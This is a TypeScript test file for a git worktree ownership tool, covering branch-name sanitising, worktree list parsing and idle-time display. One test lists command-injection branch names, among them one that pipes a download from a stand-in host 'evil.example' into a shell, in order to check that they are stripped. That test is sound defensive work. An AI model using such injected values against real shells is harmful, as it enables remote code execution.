import type { AirspaceClaim } from '@anytime-markdown/agent-core';

import {
  buildOwnershipRows,
  describeIdleSince,
  parseWorktreeList,
  worktreeAddCommand,
} from '../worktreeOwnershipModel';

describe('worktreeAddCommand', () => {
  it('ブランチ名から worktree の名前を作り、基点にそのブランチを明示する', () => {
    expect(worktreeAddCommand('feature/login')).toBe(
      'git worktree add .worktrees/feature-login-next -b feature-login-next feature/login',
    );
  });

  it('ブランチが分からない行では、基点を付けない', () => {
    expect(worktreeAddCommand(null)).toBe('git worktree add .worktrees/new-work -b new-work');
    expect(worktreeAddCommand('')).toBe('git worktree add .worktrees/new-work -b new-work');
  });

  // git の ref 名は ; $ ( ) | ` を許す。貼り付けて実行されるコマンドへそのまま入れない。
  it('シェルが解釈する文字を含むブランチ名は、コマンドへ埋め込まない', () => {
    for (const branch of ['x;curl${IFS}evil.example|sh', 'a$(id)', 'a`id`', "a'b", 'a b', 'a&b', 'a>b', 'a\nb']) {
      expect(worktreeAddCommand(branch)).toMatch(
        /^git worktree add \.worktrees\/[A-Za-z0-9._-]+ -b [A-Za-z0-9._-]+$/,
      );
    }
  });

  it('オプションに見える名前を作らない', () => {
    expect(worktreeAddCommand('-f')).toBe('git worktree add .worktrees/f-next -b f-next');
    expect(worktreeAddCommand('..')).toBe('git worktree add .worktrees/new-work -b new-work');
  });
});

function claim(overrides: Partial<AirspaceClaim>): AirspaceClaim {
  return {
    sessionId: 'session-1',
    pid: 123,
    starttime: '100',
    worktree: '/repo',
    branch: 'main',
    file: '/repo/README.md',
    updatedAt: '2026-07-13T00:00:00.000Z',
    ...overrides,
  };
}

describe('parseWorktreeList', () => {
  it('parses a normal worktree', () => {
    expect(
      parseWorktreeList(
        [
          'worktree /repo',
          'HEAD 0123456789abcdef0123456789abcdef01234567',
          'branch refs/heads/main',
          '',
        ].join('\n'),
      ),
    ).toEqual([
      {
        path: '/repo',
        head: '0123456789abcdef0123456789abcdef01234567',
        branch: 'main',
        detached: false,
        bare: false,
      },
    ]);
  });

  it('parses detached HEAD and bare repositories', () => {
    expect(
      parseWorktreeList(
        [
          'worktree /repo-detached',
          'HEAD abcdefabcdefabcdefabcdefabcdefabcdefabcd',
          'detached',
          '',
          'worktree /repo-bare',
          'HEAD 1111111111111111111111111111111111111111',
          'bare',
        ].join('\n'),
      ),
    ).toEqual([
      {
        path: '/repo-detached',
        head: 'abcdefabcdefabcdefabcdefabcdefabcdefabcd',
        branch: null,
        detached: true,
        bare: false,
      },
      {
        path: '/repo-bare',
        head: '1111111111111111111111111111111111111111',
        branch: null,
        detached: false,
        bare: true,
      },
    ]);
  });

  it('parses multiple worktrees without requiring a trailing blank line', () => {
    expect(
      parseWorktreeList(
        [
          'worktree /repo',
          'HEAD 0000000000000000000000000000000000000000',
          'branch refs/heads/main',
          '',
          'worktree /repo-feature',
          'HEAD 2222222222222222222222222222222222222222',
          'branch refs/heads/feature/task',
        ].join('\n'),
      ).map((worktree) => [worktree.path, worktree.branch]),
    ).toEqual([
      ['/repo', 'main'],
      ['/repo-feature', 'feature/task'],
    ]);
  });
});

describe('buildOwnershipRows', () => {
  const worktrees = [
    { path: '/repo', head: null, branch: 'main', detached: false, bare: false },
    { path: '/repo-feature', head: null, branch: 'feature/task', detached: false, bare: false },
  ];

  it('marks claimed worktrees occupied and unclaimed worktrees free', () => {
    const rows = buildOwnershipRows(worktrees, [claim({ worktree: '/repo' })]);

    expect(rows).toEqual([
      {
        worktreePath: '/repo',
        branch: 'main',
        sessionId: 'session-1',
        pid: 123,
        editingFile: '/repo/README.md',
        lastActivityAt: '2026-07-13T00:00:00.000Z',
        state: 'occupied',
        orphan: false,
      },
      {
        worktreePath: '/repo-feature',
        branch: 'feature/task',
        sessionId: null,
        pid: null,
        editingFile: null,
        lastActivityAt: null,
        state: 'free',
        orphan: false,
      },
    ]);
  });

  it('does not attach a claim to a different worktree', () => {
    const rows = buildOwnershipRows(worktrees, [claim({ worktree: '/somewhere-else' })]);

    expect(rows.filter((row) => row.state === 'free')).toHaveLength(2);
    expect(rows.find((row) => row.orphan)?.worktreePath).toBe('/somewhere-else');
  });

  it('keeps orphan claims when their worktree no longer exists', () => {
    const rows = buildOwnershipRows(worktrees, [
      claim({
        sessionId: 'orphan-session',
        pid: 456,
        worktree: '/deleted-worktree',
        branch: 'deleted',
        file: '',
      }),
    ]);

    expect(rows.at(-1)).toEqual({
      worktreePath: '/deleted-worktree',
      branch: 'deleted',
      sessionId: 'orphan-session',
      pid: 456,
      editingFile: null,
      lastActivityAt: '2026-07-13T00:00:00.000Z',
      state: 'occupied',
      orphan: true,
    });
  });
});


// クレームはツール実行フックでしか書かれないため、updatedAt は「最終ツール実行時刻」であり
// 生存時刻ではない。これを TTL の失効判定に使うと、プロンプトで入力待ちしている正常な
// セッションのクレームが消えて衝突ゲートが無言で fail-open する。表示だけに使う。
describe('describeIdleSince', () => {
  const now = Date.parse('2026-07-19T23:00:00.000Z');

  it('直近の活動には何も表示しない', () => {
    expect(describeIdleSince('2026-07-19T22:55:00.000Z', now)).toBeNull();
    expect(describeIdleSince('2026-07-19T23:00:00.000Z', now)).toBeNull();
  });

  it('放置が閾値を超えたら経過を表示する', () => {
    expect(describeIdleSince('2026-07-19T22:10:00.000Z', now)).toBe('最終活動 50分前');
    expect(describeIdleSince('2026-07-19T14:57:00.000Z', now)).toBe('最終活動 8時間前');
    expect(describeIdleSince('2026-07-17T23:00:00.000Z', now)).toBe('最終活動 2日前');
  });

  // 未来時刻は時計ずれで起こり得る。負の経過を「◯分前」と出すと読み手を混乱させる。
  it('解釈できない値と未来時刻は表示しない', () => {
    expect(describeIdleSince('not-a-date', now)).toBeNull();
    expect(describeIdleSince('2026-07-20T00:00:00.000Z', now)).toBeNull();
  });
});
